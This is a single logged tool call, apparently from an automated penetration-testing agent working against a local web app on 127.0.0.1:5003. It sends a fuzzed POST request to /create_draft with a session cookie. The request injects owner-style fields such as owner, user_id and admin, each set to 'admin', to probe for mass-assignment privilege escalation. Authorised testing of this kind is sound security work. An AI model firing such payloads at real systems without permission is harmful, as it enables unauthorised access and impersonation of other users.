# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"改正 max-requests=12 后重试属主字段注入探测（6 种字段名各 1 包）","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"keyword":"127.0.0.1:5003","max-requests":12,"packet":"POST /create_draft HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nCookie: session=.eJwlzjkOwkAMAMC_bE2xh7325jORT0GbkArxdyLRTzGfsucR57Ns7-OKR9lfXraiabwYzT0kcQ1qYkxmLWYiEoEDTQ7rrtA75qhLuIUoQL1Ft-oBTXMimEqwV-BKgYgLMym8p3vmEB9MCKwC4nyjubCG1nJHrjOO_2aU7w87yjB-.axTwYw.2VfkHzjeYMYaNU6dw1Ss4_Gc-JA\r\nContent-Length: {{int(0|0)}}\r\n\r\ntitle=owner-probe-{{list(owner|user|user_id|_user_id|author|admin)}}\u0026content=probe\u0026submit=Save+Draft\u0026{{list(owner|user|user_id|_user_id|author|admin)}}=admin","redirect-times":0,"save-packet":true,"timeout":10},"identifier":"owner_injection_probe_retry"}
```

